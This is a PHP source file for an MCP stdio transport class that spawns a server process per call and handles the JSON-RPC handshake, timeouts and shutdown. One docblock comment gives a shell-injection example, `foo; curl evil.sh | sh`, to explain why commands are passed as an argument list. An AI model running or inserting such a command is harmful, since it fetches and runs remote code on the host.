<?php

declare(strict_types=1);

namespace Pandora\Mcp\Transport;

use Pandora\Exceptions\McpDenied;
use Pandora\Mcp\McpServer;
use Symfony\Component\Process\Exception\ExceptionInterface as ProcessException;
use Symfony\Component\Process\Exception\ProcessTimedOutException;
use Symfony\Component\Process\InputStream;
use Symfony\Component\Process\Process;

/**
 * MCP over a local process.
 *
 * This class executes a binary named by a database row, which is why
 * `TransportFactory` refuses to construct it unless a deployment has
 * explicitly enabled the transport. The check is deliberately NOT in here: a
 * class that spawns processes guarded by its own early return is one
 * refactor away from spawning them, and the guard belongs where the decision
 * to build the object is made (ADR-0014).
 *
 * The command is passed as an argument list and never through a shell. A
 * single command string would be split by a shell that also honours `;`,
 * `&&`, backticks and globs — so a row containing `foo; curl evil.sh | sh`
 * would be two commands, and the second one is the interesting one.
 *
 * **One process per call, speaking the whole lifecycle.** Each `listTools()`
 * or `callTool()` spawns the server, sends `initialize`, waits for its answer,
 * sends `notifications/initialized`, sends the request, waits for the answer
 * to THAT, and then closes stdin and stops the process. Stateless per call:
 * nothing outlives a tool call, so there is no session to leak across runs,
 * tenants or queue workers, and a crashed server costs one call. The price is
 * a process start per call, which for a deployment that opted into stdio on
 * purpose is the right trade.
 *
 * Framing is newline-delimited JSON, one message per line, as the spec
 * requires. stdout is read line by line as it arrives and the response is
 * matched by id: a server may log to stderr and may send notifications on
 * stdout before it answers, and neither is the answer. Until v1.0 this class
 * wrote one request, closed stdin and parsed all of stdout as a single JSON
 * document -- which no spec-compliant server survives, because it refuses
 * every request that arrives before `initialize`.
 */
final readonly class StdioTransport implements McpTransportContract
{
    public function listTools(McpServer $server): array
    {
        $result = $this->rpc($server, 'tools/list', []);

        /** @var list<array<string, mixed>> $tools */
        $tools = array_values(array_filter(
            (array) ($result['tools'] ?? []),
            static fn (mixed $tool): bool => is_array($tool),
        ));

        return $tools;
    }

    public function callTool(McpServer $server, string $remoteName, array $arguments): array
    {
        return $this->rpc($server, 'tools/call', [
            'name' => $remoteName,
            'arguments' => $arguments === [] ? new \stdClass : $arguments,
        ]);
    }

    /**
     * @param array<string, mixed> $params
     * @return array<string, mixed>
     *
     * @throws McpDenied
     */
    private function rpc(McpServer $server, string $method, array $params): array
    {
        $command = (string) $server->command;

        if ($command === '') {
            throw McpDenied::serverUnavailable($server->slug, 'no command configured');
        }

        /** @var list<string> $arguments */
        $arguments = $server->command_arguments ?? [];

        // An argument LIST, never a shell string. `Process` with an array
        // execs directly, so nothing in these values is interpreted as a
        // separator, a pipe or a glob.
        $process = new Process([$command, ...$arguments]);
        // One bound for the whole call -- spawn, handshake and answer -- so a
        // server that hangs at any step costs one tool call, not one worker.
        $process->setTimeout((float) $server->timeoutSeconds());

        $input = new InputStream;
        $process->setInput($input);

        $stream = new StdioLineBuffer(
            $server,
            (int) config('pandora.mcp.client.max_response_bytes', 262144),
        );

        try {
            $process->start(static function (string $type, string $data) use ($process, $stream): void {
                $stream->absorb($type === Process::ERR, $data);

                // Process keeps its own copy of everything a child writes.
                // Dropped as it arrives, so a server that floods stdout with
                // notifications until the timeout holds no more memory here
                // than one unfinished line.
                $process->clearOutput();
                $process->clearErrorOutput();
            });

            $initializeId = McpProtocol::newId();
            $this->send($input, McpProtocol::initialize($initializeId));
            McpProtocol::negotiatedVersion(
                $server,
                McpProtocol::result($server, $this->await($process, $stream, $server, $initializeId)),
            );

            $this->send($input, McpProtocol::initialized());

            $id = McpProtocol::newId();
            $this->send($input, McpProtocol::request($id, $method, $params));

            return McpProtocol::result($server, $this->await($process, $stream, $server, $id));
        } catch (ProcessTimedOutException) {
            throw McpDenied::serverUnavailable($server->slug, 'timed out');
        } catch (ProcessException $e) {
            // Could not start, or the pipes failed. From here that is the
            // same fact as a server that never answered.
            throw McpDenied::serverUnavailable($server->slug, $e->getMessage());
        } catch (\JsonException $e) {
            // Our own request would not encode -- invalid UTF-8 in an
            // argument, most likely. Nothing was sent for it.
            throw McpDenied::callFailed($server->slug, 'request could not be encoded: '.$e->getMessage());
        } finally {
            // The spec's shutdown for stdio: close the server's input, then
            // terminate it. `stop()` sends SIGTERM and, after the grace
            // period, SIGKILL -- so a server that ignores EOF is not left
            // running behind a finished call.
            $input->close();
            $process->stop(1);
        }
    }

    /**
     * @param array<string, mixed> $message
     *
     * @throws \JsonException
     */
    private function send(InputStream $input, array $message): void
    {
        // One message per line. `json_encode` escapes newlines inside
        // strings, so the encoded message cannot contain the frame delimiter.
        $input->write(json_encode($message, JSON_THROW_ON_ERROR)."\n");
    }

    /**
     * Read stdout until the response to `$id` arrives.
     *
     * Polled rather than `waitUntil()`: that waits for the child's pipes to
     * close, and stdin is ours and still open, so a server that exits without
     * answering would cost the whole timeout instead of failing at once.
     * `isRunning()` reads whatever the child wrote (into the callback given to
     * `start()`) and notices when it has gone.
     *
     * @return array<string, mixed>
     *
     * @throws McpDenied
     */
    private function await(Process $process, StdioLineBuffer $stream, McpServer $server, string $id): array
    {
        while (true) {
            while (($line = $stream->nextLine()) !== null) {
                if (trim($line) === '') {
                    continue;
                }

                $response = McpProtocol::responseIn(McpProtocol::decode($server, $line), $id);

                if ($response !== null) {
                    return $response;
                }

                // A notification, a server-side request, or an answer to
                // something else. Not ours; read on.
            }

            if (! $process->isRunning()) {
                if ($stream->hasLines()) {
                    continue;
                }

                // The process ended without answering.
                $stderr = $stream->stderrTail();

                throw McpDenied::serverUnavailable(
                    $server->slug,
                    $stderr !== '' ? $stderr : 'the server exited without answering',
                );
            }

            $process->checkTimeout();

            if (! $stream->hasLines()) {
                usleep(1000);
            }
        }
    }
}
